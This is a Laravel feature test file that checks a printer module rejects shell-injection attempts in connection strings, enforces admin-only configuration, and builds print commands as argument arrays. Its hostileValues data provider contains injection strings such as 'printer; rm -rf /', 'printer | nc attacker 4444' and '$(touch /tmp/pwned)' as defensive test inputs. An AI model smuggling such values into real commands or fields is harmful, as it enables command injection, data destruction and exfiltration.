<?php

namespace Tests\Feature\Printing;

use App\Models\Organization\Organization;
use App\Models\Organization\Team;
use App\Models\System\OnboardingProgress;
use App\Models\User\Role;
use App\Models\User\User;
use App\Services\PrinterConnectionService;
use App\Services\Printing\Drivers\DymoLabelDriver;
use Illuminate\Foundation\Http\Middleware\ValidateCsrfToken;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Process\PendingProcess;
use Illuminate\Support\Facades\Process;
use Laravel\Sanctum\Sanctum;
use Tests\TestCase;

// The driver file holds several classes, so it is not PSR-4 autoloadable
require_once __DIR__.'/../../../app/Services/Printing/BasePrinterDriver.php';

class PrinterConnectionStringTest extends TestCase
{
    use RefreshDatabase;

    protected function setUp(): void
    {
        parent::setUp();
        $this->withoutMiddleware(ValidateCsrfToken::class);
    }

    protected function makeUser(string $slug, array $permissions): User
    {
        $org = Organization::factory()->create(['status' => 'active']);
        $team = Team::factory()->create(['organization_id' => $org->id]);
        $role = Role::firstOrCreate(['slug' => $slug], ['name' => ucfirst($slug), 'permissions' => $permissions]);
        $user = User::factory()->create(['organization_id' => $org->id, 'current_team_id' => $team->id, 'is_active' => true]);
        $user->roles()->attach($role->id, ['organization_id' => $org->id, 'team_id' => null]);
        $team->users()->attach($user->id, ['role' => 'admin']);
        OnboardingProgress::create([
            'user_id' => $user->id,
            'organization_id' => $org->id,
            'started_at' => now()->subHour(),
            'completed_at' => now(),
            'current_step' => 'completed',
            'steps_completed' => ['welcome', 'profile', 'organization', 'team'],
        ]);

        return $user;
    }

    protected function printerPayload(string $connection): array
    {
        return [
            'name' => 'Label printer',
            'printer_type' => 'cups',
            'connection_string' => $connection,
            'driver' => 'dymo_label',
        ];
    }

    public static function hostileValues(): array
    {
        return [
            'command substitution' => ['$(touch /tmp/pwned)'],
            'backticks' => ['`id`'],
            'semicolon' => ['printer; rm -rf /'],
            'quote breakout' => ['x" && id && echo "'],
            'pipe' => ['printer | nc attacker 4444'],
            'ampersand' => ['printer & id'],
            'newline' => ["printer\nid"],
            'space' => ['two words'],
        ];
    }

    /**
     * @dataProvider hostileValues
     */
    public function test_shell_metacharacters_are_rejected(string $value): void
    {
        $admin = $this->makeUser('admin', ['admin.access']);

        $this->actingAs($admin)
            ->post('/printing/printers', $this->printerPayload($value))
            ->assertSessionHasErrors('connection_string');

        $this->assertDatabaseMissing('organization_printers', ['connection_string' => $value]);
    }

    public static function validValues(): array
    {
        return [
            'network' => ['192.168.1.50:9100'],
            'hostname' => ['zebra-01.local:9100'],
            'cups queue' => ['Zebra_ZD420'],
            'usb device' => ['/dev/usb/lp0'],
            'ipp uri' => ['ipp://printserver/printers/dymo'],
        ];
    }

    /**
     * @dataProvider validValues
     */
    public function test_real_connection_strings_are_accepted(string $value): void
    {
        $admin = $this->makeUser('admin', ['admin.access']);

        $this->actingAs($admin)
            ->post('/printing/printers', $this->printerPayload($value))
            ->assertSessionHasNoErrors();

        $this->assertDatabaseHas('organization_printers', ['connection_string' => $value]);
    }

    public function test_only_admins_can_configure_printers(): void
    {
        $lister = $this->makeUser('lister', ['inventory.view']);

        $this->actingAs($lister)->get('/printing/printers')->assertOk();
        $this->actingAs($lister)->post('/printing/printers', $this->printerPayload('Zebra_ZD420'))->assertForbidden();
        $this->assertDatabaseCount('organization_printers', 0);
    }

    public function test_print_command_is_an_argument_array(): void
    {
        Process::fake();
        $hostile = '$(touch /tmp/pwned)';
        $driver = new DymoLabelDriver((object) ['connection_string' => $hostile]);

        $this->assertSame('lp', $driver->printCommand('/tmp/label')[0]);
        $this->assertSame(['lp', '-d', $hostile, '/tmp/label'], $driver->printCommand('/tmp/label'));

        $driver->print('<label/>');

        Process::assertRan(fn (PendingProcess $process) => is_array($process->command)
            && $process->command[0] === 'lp'
            && $process->command[2] === $hostile);
    }

    public function test_admin_can_open_create_page(): void
    {
        $admin = $this->makeUser('admin', ['admin.access']);

        $this->actingAs($admin)->get('/printing/printers/create')->assertOk();
    }

    public function test_add_discovered_validates_and_requires_admin(): void
    {
        $lister = $this->makeUser('lister', ['inventory.view']);
        Sanctum::actingAs($lister, ['*']);
        $this->postJson('/api/api/v1/printing/printers/add-discovered', [
            'name' => 'Zebra', 'type' => 'cups', 'connection_string' => 'Zebra_ZD420', 'driver' => 'zebra_zpl',
        ])->assertForbidden();

        $admin = $this->makeUser('admin', ['admin.access']);
        Sanctum::actingAs($admin, ['*']);
        $this->postJson('/api/api/v1/printing/printers/add-discovered', [
            'name' => 'Zebra', 'type' => 'usb', 'connection_string' => '$(id)', 'driver' => 'evil',
        ])->assertStatus(422)->assertJsonValidationErrors(['connection_string', 'driver']);

        $this->assertDatabaseCount('organization_printers', 0);
    }

    public function test_local_printing_only_writes_to_printer_device_nodes(): void
    {
        $target = storage_path('framework/testing/should-not-exist.php');
        @unlink($target);
        $send = new \ReflectionMethod(PrinterConnectionService::class, 'sendToLocalPrinter');
        $service = app(PrinterConnectionService::class);

        $this->assertFalse($send->invoke($service, $target, '<?php echo 1;'));
        $this->assertFileDoesNotExist($target);
    }
}
